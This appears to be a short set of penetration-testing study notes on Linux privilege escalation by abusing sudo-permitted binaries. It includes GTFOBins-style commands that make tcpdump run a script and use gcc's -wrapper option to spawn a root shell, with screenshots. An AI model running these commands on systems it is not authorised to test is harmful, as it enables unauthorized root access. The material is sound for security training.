### Abusing Sudo:

sudo -l

![image](https://github.com/user-attachments/assets/feda9342-1949-4246-8806-60d1fc742d04)

https://gtfobins.github.io/gtfobins/tcpdump/

COMMAND='id'

TF=$(mktemp)

echo "$COMMAND" > $TF

chmod +x $TF

tcpdump -ln -i lo -w /dev/null -W 1 -G 1 -z $TF

![image](https://github.com/user-attachments/assets/ee7debed-6084-4f0e-80e5-441ea7ea2d6f)

![image](https://github.com/user-attachments/assets/74afe635-3f55-4a0f-b590-fada6f0ac1ff)

![image](https://github.com/user-attachments/assets/26c374dd-92a1-49b0-9e1b-39035de06803)

![image](https://github.com/user-attachments/assets/a3f84059-4be5-4690-b128-551f1af532fa)

![image](https://github.com/user-attachments/assets/f2d9a72d-b8a4-4807-8103-3d9087f4e908)

Another example using GCC:

https://gtfobins.github.io/gtfobins/gcc/

sudo gcc -wrapper /bin/sh,-s .

![image](https://github.com/user-attachments/assets/26115f42-6a7d-4f71-87a3-51dbc92a35ed)

![image](https://github.com/user-attachments/assets/545a7476-7035-4da0-bf92-db083b87a6e2)

